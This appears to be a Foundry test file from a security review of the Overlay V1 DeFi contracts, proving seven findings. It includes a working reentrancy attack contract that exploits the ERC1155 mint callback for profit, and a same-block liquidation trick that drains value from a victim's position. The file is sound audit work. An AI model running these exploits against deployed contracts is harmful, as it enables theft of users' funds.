// SPDX-License-Identifier: MIT
pragma solidity ^0.8.7;

import "./ReviewABase.sol";

/// Attacker that unwinds inside the ERC1155 mint callback of its own build,
/// while ERC1155Supply.totalSupply(id) has not yet been increased.
contract ReentrantUserA {
    OverlayV1OVLCollateral public c;
    bool public armed;
    constructor(OverlayV1OVLCollateral _c) { c = _c; }
    function approve(IOverlayTokenNew t) external { t.approve(address(c), type(uint256).max); }
    function build(address m, uint col, uint lev, bool isLong, bool _armed) external returns (uint id) {
        armed = _armed;
        id = c.build(m, col, lev, isLong, 0);
        armed = false;
    }
    function unwind(uint id, uint shares) external { c.unwind(id, shares); }
    function onERC1155Received(address, address, uint256 id, uint256 amount, bytes calldata) external returns (bytes4) {
        if (armed) { armed = false; c.unwind(id, amount); }
        return this.onERC1155Received.selector;
    }
}

contract ReviewATest is ReviewABase {

    function setUp() public { _setUpAll(); }

    // ---------------------------------------------------------------- A-01
    /// IOverlayTokenNew.transferMint / transferBurn move balances without touching _totalSupply.
    function test_A01_transferMintBurn_leave_totalSupply_stale() public {
        UserA alice = _user(1000e18);
        UserA bob = _user(1000e18);
        uint supply0 = ovl.totalSupply();

        // bob loses on a short, alice wins on a long; both through the normal collateral flow
        uint idA = alice.build(collateral, address(market), 1000e18, 1, true);
        uint idB = bob.build(collateral, address(market), 1000e18, 1, false);
        vm.warp(T0 + 60);
        marketFeed.setTick(45000); // base/quote price up ~10.5% (base address > quote address, so lower tick)
        alice.unwind(collateral, idA, collateral.balanceOf(address(alice), idA));
        bob.unwind(collateral, idB, collateral.balanceOf(address(bob), idB));

        address[] memory who = new address[](4);
        who[0] = address(alice); who[1] = address(bob); who[2] = address(collateral); who[3] = FEE_TO;
        uint sum = _sumBalances(who);
        emit log_named_uint("totalSupply", ovl.totalSupply());
        emit log_named_uint("sum of balances", sum);
        require(ovl.totalSupply() == supply0, "supply moved");
        require(sum != ovl.totalSupply(), "no drift");
        require(ovl.balanceOf(address(alice)) > 1000e18, "alice should profit (mint)");
    }

    // ---------------------------------------------------------------- A-02
    /// Unwind adds the exit fee to `fees` but the collateral contract never receives it:
    /// the fee pot is unbacked, so disburse() pays it out of other traders' collateral
    /// and the last trader out cannot unwind.
    function test_A02_exit_fee_unbacked_last_unwinder_stuck() public {
        UserA alice = _user(1000e18);
        UserA bob = _user(1000e18);
        uint idA = alice.build(collateral, address(market), 1000e18, 5, true);
        vm.warp(T0 + 2);
        uint idB = bob.build(collateral, address(market), 1000e18, 5, true);
        vm.warp(T0 + 3);

        alice.unwind(collateral, idA, collateral.balanceOf(address(alice), idA));
        emit log_named_uint("fees counter", collateral.fees());
        emit log_named_uint("collateral OVL balance", ovl.balanceOf(address(collateral)));
        (,,,,,, uint costB) = collateral.positions(idB);
        emit log_named_uint("bob position cost", costB);
        require(ovl.balanceOf(address(collateral)) < costB + collateral.fees(), "backed");

        collateral.disburse(); // anyone may call
        uint sharesB = collateral.balanceOf(address(bob), idB);
        vm.expectRevert();
        bob.unwind(collateral, idB, sharesB);
    }

    function test_A02b_single_trader_disburse_reverts() public {
        UserA alice = _user(1000e18);
        uint idA = alice.build(collateral, address(market), 1000e18, 1, true);
        vm.warp(T0 + 2);
        alice.unwind(collateral, idA, collateral.balanceOf(address(alice), idA));
        require(collateral.fees() > ovl.balanceOf(address(collateral)), "backed");
        vm.expectRevert();
        collateral.disburse();
    }

    // ---------------------------------------------------------------- A-03
    function _a03(bool reenter) internal returns (uint finalBal, uint victimValueAfter) {
        UserA victim = _user(100000e18);
        uint idV = victim.build(collateral, address(market), 100000e18, 1, true);
        vm.warp(T0 + 2);

        ReentrantUserA att = new ReentrantUserA(collateral);
        ovl.mint(address(att), 2000e18);
        att.approve(ovl);

        uint id1 = att.build(address(market), 1000e18, 1, true, false);
        uint s1 = collateral.balanceOf(address(att), id1);
        uint id2 = att.build(address(market), 900e18, 1, true, reenter);
        require(id1 == id2, "same block position");
        if (!reenter) att.unwind(id2, collateral.balanceOf(address(att), id2) - s1);
        att.unwind(id1, collateral.balanceOf(address(att), id1));
        finalBal = ovl.balanceOf(address(att));
        victimValueAfter = collateral.value(idV);
    }

    function test_A03_erc1155_callback_unwind_with_stale_totalSupply() public {
        uint snap = vm.snapshotState();
        (uint honest, uint victimHonest) = _a03(false);
        vm.revertToState(snap);
        (uint attack, uint victimAttack) = _a03(true);
        emit log_named_uint("attacker end balance honest", honest);
        emit log_named_uint("attacker end balance attack", attack);
        emit log_named_uint("victim value honest", victimHonest);
        emit log_named_uint("victim value attack", victimAttack);
        require(attack > 2000e18, "no outright profit");
        require(attack > honest, "no gain over honest");
    }

    // ---------------------------------------------------------------- A-04
    function _a04(bool attack) internal returns (uint victimOut, uint attackerOut) {
        UserA att = _user(100e18);
        UserA victim = _user(1000e18);
        uint idAtt;
        if (attack) {
            // same block: build at 15x, liquidate it at once (spread alone puts it under maintenance)
            idAtt = att.build(collateral, address(market), 100e18, 15, true);
            att.liquidate(collateral, idAtt, address(att));
        }
        uint idV = victim.build(collateral, address(market), 1000e18, 15, true);
        if (attack) require(idV == idAtt, "victim lands in liquidated position");
        vm.warp(T0 + 2);
        if (attack) {
            uint b0 = ovl.balanceOf(address(att));
            att.unwind(collateral, idAtt, collateral.balanceOf(address(att), idAtt)); // liquidated shares
            attackerOut = ovl.balanceOf(address(att)) - b0;
        }
        uint v0 = ovl.balanceOf(address(victim));
        uint vShares = collateral.balanceOf(address(victim), idV);
        (,,,, uint posShares,,) = collateral.positions(idV);
        if (attack) {
            // the victim can no longer exit its whole position
            require(posShares < vShares, "victim shares still backed");
            vm.expectRevert();
            victim.unwind(collateral, idV, vShares);
            vShares = posShares; // best the victim can do
        }
        victim.unwind(collateral, idV, vShares);
        victimOut = ovl.balanceOf(address(victim)) - v0;
    }

    function test_A04_liquidated_position_revived_by_same_block_build() public {
        uint snap = vm.snapshotState();
        (uint victimHonest, ) = _a04(false);
        vm.revertToState(snap);
        (uint victimAttacked, uint attackerOut) = _a04(true);
        emit log_named_uint("victim payout, no attacker", victimHonest);
        emit log_named_uint("victim payout, attacked", victimAttacked);
        emit log_named_uint("attacker payout from liquidated shares", attackerOut);
        require(attackerOut > 0, "liquidated shares paid nothing");
        require(victimAttacked < victimHonest, "victim not hurt");
    }

    // ---------------------------------------------------------------- A-05
    /// Market liquidity is converted to ETH using the ETH slot of ovlFeed, not marketFeed.
    function test_A05_depth_depends_on_ovlFeed_token_order() public {
        // Same marketFeed (ETH is token1), same OVL price (tick 0 -> 1:1 both ways);
        // only the ovlFeed token order differs.
        MockPoolA ovlFeedEth0 = new MockPoolA(ETH, address(ovl), 0, 1e24);
        OverlayV1UniswapV3Market m2 = _deployMarket(ovlFeedEth0, marketFeed);
        vm.warp(T0 + 10);
        uint d1 = market.depth();
        uint d2 = m2.depth();
        emit log_named_uint("depth, ovlFeed ETH=token1", d1);
        emit log_named_uint("depth, ovlFeed ETH=token0", d2);
        require(d1 > d2 * 50, "depth should not depend on ovlFeed order");
        // effect: OI cap of the second market is ~100x smaller
        emit log_named_uint("oiCap m1", market.oiCap());
        emit log_named_uint("oiCap m2", m2.oiCap());
    }

    // ---------------------------------------------------------------- A-06
    /// adjustGlobalParams takes uint16 for an 18-decimal fee: 0.15% (1.5e15) cannot be expressed.
    function test_A06_adjustGlobalParams_uint16_fee_unusable() public {
        require(mothership.fee() == .0015e18, "initial fee");
        mothership.adjustGlobalParams(15, 5000, FEE_TO); // "0.15%" and "50%" in the MIN_FEE/MAX_FEE bps scale
        emit log_named_uint("fee after adjust", mothership.fee());
        require(mothership.fee() == 15, "fee");
        UserA alice = _user(1000e18);
        alice.build(collateral, address(market), 1000e18, 1, true);
        emit log_named_uint("fees collected on 1000 OVL build", collateral.fees());
        require(collateral.fees() < 1e6, "fee effectively zero");
    }

    // ---------------------------------------------------------------- A-07
    function test_A07_enableCollateral_after_disable_reverts() public {
        mothership.disableCollateral(address(collateral));
        require(mothership.collateralActive(address(collateral)), "flag never cleared");
        vm.expectRevert(bytes("OVLV1:!disabled"));
        mothership.enableCollateral(address(collateral));
    }
}
